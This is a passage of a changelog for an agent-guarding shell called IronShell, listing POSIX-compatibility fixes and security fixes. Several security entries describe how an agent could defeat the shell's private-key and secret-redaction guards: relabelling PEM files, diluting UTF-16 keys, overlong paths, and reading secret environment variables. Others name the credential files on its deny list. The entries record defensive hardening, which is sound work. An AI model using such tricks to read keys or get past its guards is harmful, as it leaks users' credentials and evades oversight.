  `IRONVAULT_`, `IRONWORKS_`, `VLLM_`, `LLAMACPP_`, `LLAMA_CPP_`, `LMSTUDIO_`,
  `SGLANG_`, and `TENSORRT_LLM_` to `env_name_steers_children`.
- **Fixed (escaped, split, and base64 `age` secret keys & KeePass `.kdbx`):**
  Extended `normalized_view_holds_key`, `normalize_key_text`, and base64 key
  scanning/redaction to catch escaped, split-literal, and 3-alignment
  base64-encoded `AGE-SECRET-KEY-` / `age-secret-key-` identities, and added
  KeePass `.kdbx`/`.kdb` vault detection (`ProtectedContent::KeePassVault`) to
  `binary_protected_kind`.
- **Fixed (`csv_columns`, `gui_find_image`, `gui_ocr`, `marketplace_search`,
  `marketplace_info`, `monitor_perf_record`, and `<workspace>/.ironshell/`):**
  `csv_columns` now enforces `check_read_jail("csv_columns", ...)` (blocking
  private keys); `gui_find_image` and `gui_ocr` are registered in
  `EXTRA_PATH_PARAMS` and check the read jail before probing existence;
  `marketplace_search` and `marketplace_info` propagate `E_POLICY_DENY`,
  `E_OUTSIDE_WORKSPACE`, and `E_BUDGET_EXCEEDED` instead of falling back to
  local cache; `monitor_perf_record` returns `E_UNIMPLEMENTED` on non-Linux
  platforms before `guard_exec_env` under its canonical name; and
  `is_governance_file` unconditionally protects `<workspace>/.ironshell/`
  (excluding `.ironshell/tmp/`) even when `IRONSHELL_RBAC_CONFIG` or
  `IRONSHELL_AUDIT_LOG` point elsewhere.
- **Fixed (atomic `zip_extract`/`tar_extract` and bounded gzip inflation):**
  `tar_list`, `tar_extract`, and `read_tar_entries` now wrap `MultiGzDecoder` in
  a byte-capped `LimitedReader` and enforce `check_archive_budget` mid-stream
  so gzip bombs stop immediately with `E_BUDGET_EXCEEDED`, while `zip_extract`
  and `tar_extract` stage extraction in a private temporary directory and commit
  transactionally so failures never clobber pre-existing files.

### Fixed (round 82b)

- `config_edit` now returns `E_BAD_STATE` (exit 76) with a clear explanation
  when an existing key cannot be edited in place (inside a YAML flow collection,
  TOML inline table, TOML table header, or YAML merge/alias), instead of
  returning a self-contradictory `E_NOT_FOUND` suggesting the same key; typo
  suggestions never self-suggest the requested key, and JSON array-object
  editing stays intact.
- `config_edit` now validates TOML, YAML, and JSON syntax up front so
  unparseable files consistently return `E_BAD_VALUE` without writing anything,
  while valid multi-document YAML keeps its `E_BAD_STATE` refusal.
- Unknown-builtin `did you mean:` hints across the CLI evaluator, `help()`,
  module-member suggestions, and the Agent HTTP API now include discoverable
  `FALLBACK_BUILTINS` (such as `from_json`, `to_json`, `from_yaml`, `to_yaml`,
  `from_csv`, `to_csv`, `open`, `group_by`, `select`, `journal`, `sql_value`)
  while continuing to omit duplicates, uncallable hyphenated aliases, and
  retired builtins.
- Updated `help("from_yaml")` documentation to accurately reflect supported
  anchors (`&a`), aliases (`*a`), merge keys (`<<:`), and literal/folded block
  scalars (with alias expansion capped by `E_BUDGET_EXCEEDED`), alongside
  genuinely refused constructs.

### POSIX subset (round 82c)

- **ERE backreferences (H1):** `ere_translate` declines any unescaped `\1`..`\9`
  in `grep -E` and `sed -E` (while keeping `\\3` and `[\3]` as literals) so
  external GNU `grep`/`sed` handles backreferences instead of silently matching
  literal digits.
- **IFS field splitting (H2):** Reworked word-splitting state tracking in
  `Shell::splice` so non-whitespace IFS delimiters immediately after a quoted
  prefix (`IFS=:; x=':a:'; "pre"$x"post"`, `IFS=' :'; x=' :a: '`) never emit
  spurious empty fields while matching bash 5.2 across the full adjacency
  matrix.
- **Arithmetic compound assignment order (H3):** `ArithEval::assign` evaluates
  the LHS variable before the RHS for all 10 compound operators (`+=`, `-=`,
  `*=`, `/=`, `%=`, `<<=`, `>>=`, `&=`, `|=`, `^=`), matching bash 5.2
  (`a=1; echo $((a += a += 1)) $a` prints `3 3`).
- **BRE interval quantifiers after anchor/start (H4):** `grep` treats BRE
  `\{m,n\}` at start of pattern or after `^`, `\(` or `\|` as literal `{m,n}`,
  while `sed` rejects dangling BRE `\{` / `*` repetitions with status 1
  (`Invalid preceding regular expression`), matching GNU grep 3.11 and GNU sed
  4.9.
- **Double-quoted `${var:-$'...'}` and `'...'` scanning (H5):** `scan_param_body`
  no longer treats `\` as escaping `'` inside single quotes of `"${...}"`, and
  double-quoted non-pattern `${var<op>...}` operands expand `$'...'` before
  re-matching the closing `}` as bash 5.2 does.
- **Command substitution comments (H6):** Unified `$(...)` scanning across
  `dollar` and `skip_dollar_paren` so unquoted `#` at token start skips comments
  until newline (`echo $(# comment )\necho hi)`).
- **`unset IFS` (M1):** `IFS` is initialized in `Shell.vars` at startup rather
  than synthesized on read, so `unset IFS` genuinely unsets `IFS` (`[ -v IFS ]`
  false, `"$IFS"` empty, `${#IFS}` 0, `${IFS-UNSET}` `"UNSET"`) while splitting,
  `read`, and `"$*"` continue using default `" \t\n"`.
- **Double-quoted backticks (M2):** `` "`...`" `` unescapes `\"` (keeping `\"`
  intact in unquoted backticks) per POSIX 2.6.3 / bash 5.2.
- **`sed` newlines in `s///` and `a`/`i`/`c` backslashes (M3):** Unescaped
  newlines in `s///` pattern or replacement (including `\\` followed by a
  newline) exit 1 with GNU's `unterminated \`s' command`, and `a`/`i`/`c` match
  GNU sed 4.9 backslash-newline handling (`1a\\` + newline + `hello` exits 1
  with `extra characters after command`).
- **`${#-}` and `${#!}` refusal (M4):** Rejected up front with status 77 like
  `$-` and `$!` instead of falling through to `${#}` with `-`/`!` operator.
- **Multi-redirection error ordering (M5):** When a later redirection fails
  expansion or validation (`echo hi > f1 > "${u:?boom}"`, `> f1 > $x`), earlier
  `>`/`>>` targets are created/truncated left to right before returning, while
  preserving word-first expansion and workspace-jail checks.
- **`touch -` / `touch -- -` (M6):** Treated as stdout like GNU coreutils
  `touch`, never creating a literal `./-` file.
- **`sed 'y'` escapes and errors (L1):** `sed 'y'` supports `\t` and standard
  GNU sed escapes and reports unterminated or unequal-length `y` commands with
  status 1 instead of declining with status 2.
- **`grep -E` start-of-expression warnings (L2):** Emits GNU grep 3.11 stderr
  warnings (`grep: warning: +/?/*/{...} at start of expression`) for quantifiers
  after `^` or other leading zero-width anchors, and treats non-interval `{` and
  unmatched `}` as literals in `grep -E`.

### Security (round 80a)

- **Fixed (`ish -b` secret env gating):** `State::get_var` now gates inherited
  secret-named process environment variables via `safety::env_secret_gated` in
  `--agent` mode, returning `[REDACTED:<NAME>]` (matching `env()`) so `$DB_PASSWORD`,
  `${OPENAI_API_KEY:0:2}`, and redirected writes cannot exfiltrate raw secrets while
  human mode and script-assigned variables keep working normally.
- **Fixed (`RegistryClient` redirect SSRF, `download_url` SSRF, and credential
  redaction):** All `RegistryClient` HTTP calls disable redirects
  (`redirect::Policy::none()`) and refuse any 3xx redirect with `E_POLICY_DENY`
  before dialing the redirect target; `checked_download_link` and registry URL
  validation enforce `IRONSHELL_NET_ALLOW`, block link-local/cloud-metadata/reserved
  addresses everywhere, restrict non-same-origin `download_url`s to public `https://`
  targets with DNS pinning, and strip embedded URL userinfo from error messages.
- **Fixed (`marketplace_publish` private-key exfiltration):** In `--agent` mode,
  `marketplace_publish` now enforces hard-link refusal, `refuse_private_key_read`,
  and bounded archive member scanning (`.tar.gz`, `.gz`, `.tar`, `.zip`) before
  reading or uploading workspace files, and both `marketplace_install` and
  `marketplace_publish` check `IRONSHELL_NET_ALLOW` against the configured registry
  URL.
- **Fixed (package archive bombs and atomic extraction):** `RegistryClient::extract_tarball`
  and `download_package` enforce decompressed byte limits (mid-stream via a
  byte-counting gzip reader) and entry-count limits (`E_BUDGET_EXCEEDED`), and
  stage archives and unpacked files in a temporary directory cleaned up on error so
  failed or hostile downloads leave zero partial files or tarballs on disk.
- **Fixed (`age` identity and DER private-key detection):** `AGE_IDENTITY_PATTERN`
  now matches case-insensitively, without `\b` word boundaries around `_`, and with
  post-quantum Bech32 payloads longer than 58 characters in both key detection and
  `redact_str`; DER private-key detection allows trailing ASCII whitespace/NUL
  padding (including keys larger than 1 KiB).
- **Fixed (`*_KEYGEN` redaction scope):** Narrowed the `_KEY` redaction exemption
  from all `*_KEYGEN` names to only the exact tool names `SSH_KEYGEN` and
  `AGE_KEYGEN`, so names like `SIGNING_KEYGEN`, `ENCRYPTION_KEYGEN`, `MASTER_KEYGEN`,
  `APP_KEYGEN`, and `DB_KEYGEN` remain redacted.
- **Fixed (`monitor_perf_stat` / `monitor_perf_record` approval binding):** Listed
  `monitor_perf_stat` and `monitor_perf_record` under their dispatched names in
  `SELF_GUARDED` and guarded via `guard_exec_env` with structured `argv`, eliminating
  the double-approval deadlock and preventing `argv.join(" ")` token collisions.
- **Fixed (`--explain` protected path parity):** `--explain` (IronShell and `-b`
  modes) now evaluates `.git` control paths, `.ironshell/audit.log`, and governance
  files as agent mode does so write/delete predictions match runtime denials.
- **Fixed (`ssh_copy_id` workspace containment order):** `ssh_copy_id` checks the
  read jail before probing file existence so missing outside-workspace paths return
  `E_OUTSIDE_WORKSPACE` instead of leaking existence via `E_NOT_FOUND`.

### Fixed (round 80b)

- `config_edit` on JSON files now returns `E_NOT_FOUND` (exit 66) with key
  suggestions when a key inside a JSON array object is missing, and
  `E_NOT_FOUND` naming the array and its length when a JSON array index is out
  of bounds, negative, or non-integer, instead of falsely reporting
  `E_BAD_STATE` ("config_edit does not edit list items"). YAML and TOML keep
  their `E_BAD_STATE` refusal for list paths.
- Unknown-builtin and unknown-module-member `did you mean:` hints omit retired
  unimplemented builtins and their aliases/module members (such as `sso.auth`,
  `cloud_deploy`, `finetune_start`, `job_submit`, `workspace_sync`,
  `repl_broadcast`, `sso_auth`), and `help("cloud")` / `help("repl")` now
  describe only their discoverable members while direct `help(...)` and direct
  calls keep their existing contracts.
- `complete()` omits uncallable hyphenated aliases (such as `get-content`,
  `get-files`, `ai-*`, `mcp-*`) so every returned completion is callable
  IronShell syntax and resolves in `help()`.

- **Renamed:** the library is `ironshell`, so Rust code that links it writes
  `use ironshell::...` (it was `iron_shell`). The language server crate, its
  folder and its binary are `ironshell-lsp` (`cargo build -p ironshell-lsp`),
  and the VS Code extension looks for `ironshell-lsp` first and then the
  `iron-shell-lsp` that 14.0.6 and earlier installed; the server is on
  crates.io as `ironshell-lsp` from 14.0.6 on. The crates.io package
  stays `iron-shell` (`cargo install iron-shell`): the crates.io name
  `ironshell` belongs to another project. A crate that depends on `iron-shell`
  names it `ironshell` in its code.
- Agent discovery omits unavailable hosted fine-tuning, SSO authentication,
  distributed job submission, cloud provider operations, workspace sync and
  REPL broadcast. Existing calls and aliases keep their coded refusals.
- **Fixed:** `nmap_scan` returned each port without its `state`, `reason` and
  `service`, and dropped the first port when nmap wrote it on the `<ports>`
  line (every scan of one port returned `[]`). It now reads nmap's XML by
  element.
- **Fixed:** every error of `age_keygen` and `ssh_keygen` showed the tool's
  name as `[REDACTED]`: the `_KEY` secret-name rule matched `_KEYGEN`.
- **Fixed:** `du`, `tree` and other walks reported a folder whose ACL denies
  this user as "a directory, not a file" (E_BAD_ARG). It is now E_OS_DENIED.
- `ai_local_generate` documents that only `max_tokens` reaches IronGate; the
  other `params` apply to an in-process backend.
- Worked examples for the optional arguments of `gh_issue`, `gh_pr`,
  `gh_repo_cmd`, `nc_listen`, `nmap_scan`, `mcp_detect`, `ai_local_generate`,
  `cloud_deploy` and `cloud_instance_create`. The `gh` examples run the real
  CLI against a loopback GraphQL endpoint (`tests/forge_examples.rs`).
- Worked examples for the optional arguments of `journalctl` (read from the
  machine's own log, checked by type on every OS), `rga_search`,
  `marketplace_search` (the local catalogue, with the registry unreachable) and
  `gui_find_image` (two PNGs the fixture draws).
- The marketplace client now speaks the registry's own protocol
  (`infra/aws/lambda`). Before, it could not read a package's detail (no
  top-level `version`) or a search result (`latest_version`), hashed the
  `{download_url}` answer of a download as if it were the archive, and checked
  an older version's archive against the newest version's digest, so
  `marketplace_install` never succeeded. The newest version is chosen by semver
  precedence; a download link must be https or the registry's own origin.
- `IRONSHELL_REGISTRY_URL` names another registry (https, or http to a loopback
  host; anything else is E_BAD_ARG, and an agent cannot set it). The package
  cache follows `IRONSHELL_CACHE_HOME` like the rest of the shell's cache.
- Worked examples for `marketplace_install` with and without a version, run
  against a loopback registry that answers as the lambda does.
- Worked examples for the optional arguments of `glab_issue` and `glab_mr`. They
  run the real `glab` against a loopback GitLab REST endpoint
  (`tests/forge_gitlab_examples.rs`).
- `glab_issue` and `glab_mr` no longer let `glab` send its usage telemetry.
  By default glab posts an event for every command to the GitLab host it talks
  to, holding the project path, the command and the name of the coding agent
  that ran it. The builtins now start glab with `GLAB_SEND_TELEMETRY=false`,
  unless that variable is already set in the shell's own environment (an agent
  cannot set it). The GitLab example test no longer turns telemetry off itself,
  and it fails if glab sends the event.
- Worked examples for the optional arguments of `monitor_tcpdump`,
  `monitor_perf_record`, `monitor_perf_stat`, `iperf3_client`, `iperf3_server`,
  `sudo_exec`, `ssh_exec`, `scp_download`, `scp_upload`, `ssh_copy_id`,
  `group_add`, `user_add`, `user_del`, `svc_create`, `fs_mount`, `fs_unmount`,
  `pkg_install`, `pkg_remove`, `pkg_add_source` and `pkg_upgrade`. They change
  the machine, so `tests/disposable_optional_examples.rs` runs them as root in
  the disposable distro (`scripts/disposable_linux_tests.sh`), against loopback
  traffic, iperf3 peers, two sshd ports, loop-mounted disk images and the Debian
  mirror, and removes what it made; the ordinary declaration tests skip them.
- **Fixed:** `monitor_perf_stat` on Linux listed perf's closing `seconds time
  elapsed`, `seconds user` and `seconds sys` lines as counters, and named the
  task-clock counter `msec task-clock`. It now reads perf's machine-readable
  report (`perf stat -x';'`), one counter per event, and each counter gains a
  `unit` field (`msec` for task-clock, often empty).
- **Fixed:** `ssh_copy_id` on Linux and macOS failed for a public key whose
  private key is not beside it (ssh-copy-id: "failed to open ID file"). Such a
  key is now appended over ssh, de-duplicated, as on Windows (`method:
  "manual"`).
- `svc_create` and `svc_delete` document the `name` Linux returns: the unit,
  `ironshell-<name>.service` (Windows returns the service, `ironshell-<name>`).
- `scripts/disposable_linux_tests.sh` finds test binaries the build script
  moves to `build/iron-shell/<hash>/out/`; it found none there before.
- Worked examples for the optional arguments of `podman_build`, `podman_run`,
  `podman_ps`, `podman_logs`, `podman_rm`, `buildah_build`, `gdb_run` and
  `mtr_trace`, run in the disposable distro by the same test against real
  podman 5.4, buildah 1.39, gdb 16 and mtr. The images are a static busybox in
  an empty image, built in the test, so no registry is reached.
- Worked examples for the optional arguments of `asdf_install`, `asdf_list`,
  `act_run`, `trivy_scan` and `lazygit_open`, run in the disposable distro
  against asdf 0.20, act 0.2.99, trivy 0.77 and lazygit 0.67 (installed from
  their checksummed GitHub releases). asdf uses a local plugin, act runs its job
  on the machine through its config file, and lazygit runs in a pseudo terminal.
- `asdf_list()` with no plugin returns one `{plugin, versions}` Record per
  plugin. It used to return every line of asdf's output, so a plugin's name was
  listed among the versions. With or without a plugin, the `*` asdf puts before
  the current version and its "No versions installed" line are dropped.
- `act_run`'s docs say that act asks which image to use when it has no config
  file, which fails with stdin closed, and how to run jobs without Docker.
  `lazygit_open`'s docs say the path must be a repository's top directory.
- Worked examples for the optional arguments of the desktop builtins
  (`gui_dialog_file_open`, `gui_dialog_file_save`, `gui_dialog_folder`,
  `gui_dialog_input`, `gui_dialog_message`, `gui_mouse_click`,
  `gui_mouse_double_click`, `gui_mouse_scroll`, `gui_notify`, `gui_screenshot`,
  `gui_screenshot_window`) and `clipboard_set`. They run in Windows Sandbox,
  never on the user's desktop: `scripts/windows_sandbox_gui_tests.ps1` builds
  `tests/sandbox_gui_examples.rs`, starts a sandbox with networking and
  clipboard sharing off, and runs it at logon (`-Tests` picks some of them). The
  test answers each dialog by its title as the example's comment says a person
  would, and checks the clicks and scrolls a test window received. No optional
  argument is left without both a supplied and an omitted example.
- **Fixed:** `gui_notify` never showed a notification on Windows. Indexing the
  toast template's text nodes made Windows PowerShell 5.1 throw "Collection was
  modified".
- **Fixed:** `gui_mouse_double_click` sent two single clicks on Windows: each
  click started its own PowerShell, which takes longer than the double-click
  time. Both clicks now go in one script.
- `gui_dialog_message`'s docs say that on Windows the dialog has only an OK
  button, so closing it in any way returns true; Escape gives false only on
  Linux and macOS.

### POSIX subset (round 80c)

- **Fixed:** `grep -w` (`-Fw`, `-Ew`, `-ow`, `-vw`, `-xw`) checked `\b...\b` instead of forbidding adjacent word characters (`[[:alnum:]_]`), inverting empty patterns and patterns starting or ending with non-word characters. It now checks non-word boundaries directly, searches forward past non-word-bounded matches, backtracks for shorter right-bounded matches, and lets `-x` take precedence over `-w`.
- **Fixed:** `head -n -0` and `head -c -0` treated `-0` as `0` and dropped all input; the leading `-` flag is now preserved separately so `-0` emits the entire input.
- **Fixed:** BRE `\+` and `\?` at pattern start or immediately after `^`, `\(` or `\|` in `sed` and `grep` were miscompiled as quantifiers instead of literal `+`/`?` as in GNU sed 4.9 and GNU grep 3.11.
- **Fixed:** `sed` `s///` and `grep -o` (BRE, `-E`, `-F -e`, multi `-e`) used leftmost-first alternation (`foo|foob` matched `foo`); they now perform POSIX leftmost-longest matching.
- **Fixed:** `${var:-...}` brace scanning broke on quoted or backslash-escaped `}` (`"${u:-"a}b"}"`, `"${u:-'a}b'}"`, `"${u:-a\}b}"`, `${u:-'a}b'}`), and ANSI-C `$'\c\\'` failed to parse while `$'\c\\a'` and `$'\c\''` mis-decoded following characters; both now match bash 5.2 byte-for-byte.
- **Fixed:** `cut` now honours `--output-delimiter` for `-b` and `-c` (between disjoint or adjacent ranges), outputs NUL (`\x00`) for `--output-delimiter=''`, and rejects `-d`/`--delimiter` and `-s`/`--only-delimited` with `-b`/`-c` (status 1).
- **Fixed:** `grep -l`/`-L` lets the last flag win (`-lL` acts as `-L`, `-Ll` as `-l`), and conflicting matchers (`-E`, `-F`, `-G`) exit 2 with `grep: conflicting matchers specified`.
- **Fixed:** `basename` stops option parsing at the first operand (matching GNU `basename`, so `basename /a/foo-b -b` strips `-b`, while `dirname` still permutes options).
- **Fixed:** `${x:off:neg_len}` (`substring expression < 0`) fails only the current line with status 1 and continues on subsequent lines (instead of exiting 127). `${u:?msg}` and `set -u` in redirections and here-strings (`<<<`) now match bash 5.2 (aborting builtins/compound commands and failing external commands with status 127 in `-c` or 1 in files/`set -e` while the script continues).
- **Fixed:** escaped `\-` inside bracket expressions (`[a\-c]`) in globs and `${x#p}` trims matches literal `-` instead of a range, and `${x#~/}` (and `##`, `%`, `%%`) expands a leading unquoted tilde. `${#?}`, `${#$}` and `${##}` return their lengths, and `$'\uD800'`..`$'\uDFFF'` / `$'\U00110000'`..`$'\U7FFFFFFF'` encode as extended UTF-8 bytes as bash 5.2 does.
- **Fixed:** `[ ... ]` errors now name `[` instead of `test`; empty, whitespace, semicolon and `#`-comment `sed` scripts (including `#n`) run in-process as GNU sed does; `[[===]]`, `[[...]]` and `[[:::]]` are rejected as unterminated per GNU sed 4.9.
- `tests/round80c_posix.rs` adds 15 regression test suites (~180 byte-exact assertions verified against GNU bash 5.2, grep 3.11, sed 4.9 and coreutils 9.7 in `C.UTF-8`).

## [14.0.6] - 2026-12-03

### Round 78 follow-up

- Updated `url` to 2.5.9 and `rustix` to 1.1.6 in both lockfiles for RUSTSEC-2026-0592 and RUSTSEC-2026-0486. The web lockfile now also uses `h2` 0.4.16 for RUSTSEC-2026-0258.
- `ish -b` matches GNU tools for Greek letters with iota subscript under `sed I` and `grep -i`, a directory reached by `sed '$p'` before any input line, and modifiers on an empty `sed` regex.
- Bash ANSI-C quoting ends a word at the NUL from `\c@`. A one-line input ending in a newline is delimited for `cut -d $'\n' -sf1`.
- The workspace read guard checks declared file paths regardless of length or line breaks. The same paths are checked by `--explain`.
- Private-key PEM detection accepts LF, CRLF, and CR line endings.
- Agent-mode safeguards recognize native age X25519 and hybrid identities in files and output, and JKS and JCEKS containers by their file structure.
- `file_patch` reports the accepted patch record formats consistently for arguments and pipeline input.

### Security (round 77a)

- **Fixed:** a path longer than 4096 bytes (`"./" * 2050 + "keys/k.pem"`) passed the round 75 key-edit refusal, so `file_replace` could change a private key file and make it readable. The refusal is now made in the write guard, on the path each write resolves to, and on each file a writer reads from (`file.copy` and a folder it copies, the `gzip`, `bzip2`, `xz` and `zstd` compressors, `db_csv_to_sqlite`, archive members). A long path, a path held in a record and a path through a linked folder are refused for every content-reading writer, and the file is left unchanged.
- **Fixed:** `rg`, `rg_search` and `rg.search` of a folder printed the body lines of a key file in it. Their matches from a file that holds a private key are dropped in agent mode, as `search_code` and `grep -r` skip it; `rga_search` and `docs_search` do the same.
- **Fixed:** `diff_values` and `config_edit` printed the old and new values of a secret setting (`db.password`, `api_token`). A record whose `path`, `field`, `key` or `name` names a secret setting now hides `old`, `new`, `value`, `before`, `after`, `old_value` and `new_value`; for `path` and `field` the last segment is the name, so a change record about `src/token_store.rs` is not hidden.
- **Changed:** key files are judged by content, not by name. The name patterns `*.pem`, `*.key`, `*.p12`, `*.pfx`, `*.p8`, `*.ppk`, the bare `id_*` names and the bare hive names `SAM`, `SYSTEM`, `SECURITY` and `SOFTWARE` were removed from the read denylist: they refused a certificate chain named `chain.pem` and its hash, and a repository file named `SECURITY`, in both modes. A DER private key, a PKCS#12 container and a registry hive are recognised by their structure in agent mode. The name list keeps the live hives under `Windows/System32/config`, `/etc/passwd`, `/etc/shadow`, `/etc/sudoers`, `.ssh/id_rsa` and `.ssh/id_ed25519`.
- **Fixed:** a String argument that named a key file was judged even when it was a value, so `config_edit("app.yaml", "db.host", "certs/good.key")` was refused as an edit of the key. Only declared path parameters (or, for a builtin with no signature, its first argument) are judged before the call; the write guard judges the rest.
- **Changed:** `tar_create`, `zip_create` and `zip_add` refuse a folder with key files in it naming each one, and take `{exclude: [...]}` as their last argument (names or globs) to leave members out.
- **Fixed:** `--explain` said `allow` for calls the run refuses because a file holds a private key. Language mode and `-b` mode now call the same content check and say `deny` with the reason, for reads, in-place edits (`>>`, `tee -a`, `sed -i`), and archive and copy builtins given a folder that holds a key.
- **Fixed:** a line `-----BEGIN ... PRIVATE KEY-----` with no base64 body under it (a runbook, a template with `<your key here>`) made the file unreadable and uneditable, and redacted the rest of the output. The marker now counts only with a body line under it, for files and for output text.
- **Fixed:** `public_key`, `public_key_pem`, `pubkey`, `key_id`, `key_usage` and `key_size` were treated as secret names, so `crypto_cert_info` showed `public_key.algorithm` as `[REDACTED]`.

### Fixed (round 77b, ops)

- **Fixed:** `net_ports()` and `net_connections()` rows now carry typed fields beside the text `local` and `peer`: `address`, `port`, `peer_address`, `peer_port` (Int, or null for a wildcard `*`), `pid` (Int, or null when the table does not say; macOS does not) and `process` (the image name when the process is visible). `net_ports() | where(.port == 8851) | .pid` finds the owner of a listener.
- **Fixed:** `net_ports()` listed no UDP socket on Windows, though its description says UDP in UNCONN. Windows now reads `Get-NetUDPEndpoint` as well, and macOS reads `netstat -an -p udp`; Linux already listed UDP (`ss -tuanp` now also gives the pid).
- **Fixed:** `tail("x.gz", n)` was `E_IO` "stream did not contain valid UTF-8"; it now names gzip data and `gzip_read`, as `cat` does.
- **Fixed:** a cut-off gzip stream and text that is not gzip both read "unexpected end of file"; they now say "the gzip data ends early" and "not gzip data (no gzip header)".

### POSIX subset (round 77c)

- **Fixed:** `sed -i p f d g` wrote `f` and then went on to `g` after a directory; it stops at the directory (`couldn't edit d: not a regular file`, status 4) and leaves the later files alone, as GNU sed does. Without `-i`, a script with a `$` address passes over a directory that follows the first file without a word, because GNU sed's look-ahead for the last line reads it as empty (`sed -n '$p' f d g` prints the last line of `g`, status 0); any other script stops at it (`read error on d`, status 4).
- **Fixed:** `[[=x=]]` and `[[.x.]]` in `sed`, `grep`, `${x#p}`-family patterns and globs. A bracket expression is read as glibc's regex compiler (sed, grep) and bash's glob matcher read it: an equivalence class or collating symbol is one character (`[[.hyphen.]]` and the other POSIX names work, `[[=ab=]]` and a non-ASCII name are errors), and the errors are GNU's with its statuses: `Unmatched [, [^, [:, [., or [=`, `Invalid character class name` (`[[:foo:]]`), `Invalid range end` (`[c-a]`, `[a-c-e]`, a class as a range end), `Invalid collation character` (a non-ASCII range end such as `[a-é]`), `unterminated `s' command` at the position GNU gives, and `character class syntax is [[:space:]], not [:space:]` (sed status 4, grep status 2) for `[:alpha:]`. A glob or trim with a bracket that is never closed keeps the `[` as itself; an unknown class name matches nothing, as in bash.
- **Fixed:** the `I` flag of `sed` (`s///I`, `/re/I`) and `grep -i` folded ASCII letters only through the regex engine's own `(?i)`, which differs from glibc for non-ASCII text. Both the pattern and the text are folded with the simple `towupper` mapping glibc uses: `é` matches `É`, `σ` matches `ς`, `i` matches `ı` (dotless) and `İ`, `k` does not match the Kelvin sign, and `[[:upper:]]` and `[[:lower:]]` keep matching every cased letter under `I`.
- **Fixed:** `$'\u0000'` and `$'\U00000000'` kept the NUL; the word ends at it, as for `\x00`. `cut -d $'\n'` with `-s`, `--only-delimited` or `--output-delimiter=S`, and with combined flags (`-sf1`), run in-process; a single line has a second, empty field (`printf 'x\n' | cut -d $'\n' -f2` is an empty line). `wc - - FILE` with standard input from a regular file pads to the width of the sizes with the size of standard input counted once for each `-`. `printf '%d' "'X"` for X from U+10FFC0 to U+10FFFF (and one past it) is the code point, not the first byte. `printf %q` of a C1 control (U+0080 to U+009F), a noncharacter or an unassigned code point of the Hangul Jamo block quotes it as `$'\302\200'`. `[ x/../a -ef a ]` is false when `x` does not exist, as on Linux.
- `tests/round77c_findings.rs` compares 113 cases with GNU bash 5.2, sed 4.9 and grep 3.11 in `C.UTF-8`.

### Security (round 75a)

- **Fixed:** an agent could edit or transform a file that holds a private key, and use the edit to defeat the read rule: `file.replace` of the PEM label made the file readable, `file.append` of 3,000 ASCII bytes to a UTF-16 key file diluted its NUL bytes under the 30% threshold so `cat` printed the key, and `config_edit(..., {dry_run: true})` returned the old value of a JWK member. In agent mode every builtin whose effect writes or deletes is now refused with E_POLICY_DENY, before its body runs, when any String among its arguments or its piped input names a file that holds a private key; only replacing the file whole, moving, removing, linking and mode changes are allowed, since they disclose nothing. `tar_create`, `zip_create` and `zip_add` judge each file a folder walk finds, `apply`'s append and copy operations judge their file, and under `ish -b` a `>>` or `tee -a` onto a key file, and `sed -i` of one, is refused. Audited write builtins: `file.replace`, `file_replace`, `text_replace`, `str_replace_in_file`, `file.patch`, `file.insert`, `file.append`, `file_append`, `file.edit`, `file.delete_lines`, `config_edit`, `json_set`, `file.copy`, `file.backup`, `db_*` imports and exports, `gzip`/`xz`/`zstd`/`bzip2_compress`, `compress`, `crypto_encrypt`, `age_encrypt`, `gpg_encrypt`, `dd_copy`, `sed_replace`, the formatters, `rsync`, `tar_create`, `zip_create`, `zip_add` (refused); `file.write`, `file.move`, `rm`, `rmdir`, `chmod`, `chown`, `touch`, `mkdir`, `fs_link`, `fs_symlink` (allowed); programs run through the approval gate as before.
- **Fixed:** 70 empty objects before a JWK's markers, or a member nested 25 or more brackets deep, made the object reader give up and the key print. The look-back from a marker is bounded by 256 KiB and by work, not by a count of objects; values nested deeper than 24 levels are skipped as opaque values instead of failing the object; objects already judged are not read again; and the parsed reading of a whole JSON, TOML or YAML document walks it with no node or depth limit.
- **Fixed:** a JWK object over 256 KiB (a 300 KB padding member, white space or newlines) in a file over 4 MiB printed, and past the reading budget the scan refused the whole file. A marker whose object cannot be read whole is now judged by its member: a quoted private member name with a key-like value (22 or more base64url characters, upper and lower case and a digit, or 40 or more) is a key, and the markers after it are judged in turn.
- **Fixed:** a UTF-16 key with ASCII text before or after it was read once ASCII made up more than 70% of the bytes. The NUL-stripped view is now scanned whenever a file holds a NUL byte, in the whole-file reading, each scan window and each region the JWK reader loads.
- **Fixed:** three YAML spellings of a private member printed: a comment after `d:` with the value on the next line, an alias used as the key (`*dn : value`), and a verbatim tag on the key (`!<tag:yaml.org,2002:str> d: value`).
- **Fixed:** stale-transaction recovery compared the state folder's name as written, so a record naming `.IRONSHELL`, `.ironshell.`, `.ironshell `, `IRONSH~1` or `.ironshell::$INDEX_ALLOCATION` was replayed into it, and a restore wrote through a hard link to a file outside the workspace. The first component is compared case-insensitively after Windows' trailing-dot, trailing-space and stream normalisation and against the canonical path (8.3 names); a file with other hard links is removed and written anew; a metadata record on such a file is refused.
- **Fixed:** about 4 KB of chat or log lines such as `{"a":[ d: lol` made the JWK reader run out of work and refuse the file as a key. Past its budget the reader now judges each marker by its member and value instead of refusing.
- **Fixed:** `--password-length Zk3p9Qw2Lm` and `--token-ttl-secret Zk3p9Qw2Lm` printed the value while the `=` forms hid it. The space form now uses the same rule; only `stdin`, `prompt`, `env` and `from` in a flag name still mark a flag whose next word is not a value.
- `tests/round75a_security.rs` covers each item with the tester's reproducers, and a table of 26 edit and transform calls over five key shapes (PEM, OpenSSH, JWK, base64 in a Kubernetes Secret, UTF-16LE PEM) checks that each is refused, prints nothing of the key and leaves the file byte for byte.

### Fixed (round 75b)

- `join_rows` no longer drops a right-hand field whose `<name>_right` name is already in use: it writes `<name>_right_2`, `_3`, and so on. A join field missing from a row is E_UNKNOWN_FIELD naming `join_rows`, the side and the row (it named `sort_by` before).
- `config_edit` of a list item (`a.0.v`, `deps[0]`) is E_BAD_STATE with a hint, and a mistyped key is E_NOT_FOUND with the nearest key paths as did-you-mean.
- `--budget` pages end with a `@hint` line naming `| budget(N, cursor)`; the last page reports `truncated=false`.
- `test_run`, `test_run_file`, `test_run_function`, `test_list` and `test_bench` refuse a directory with no Cargo.toml before the approval gate, naming the project type and the runner to use; the hint no longer garbles the plural.
- `npm.run`, `pnpm.run`, `yarn.run` and `bun.run` take `{cwd: "dir"}`. The E_TOOL_FAILED hint no longer calls an exit with an error on stderr a crash, and names a missing package.json.
- llms.txt covers agent mode, approval, syntax, config_edit, undo and paging.

### POSIX subset (round 75c)

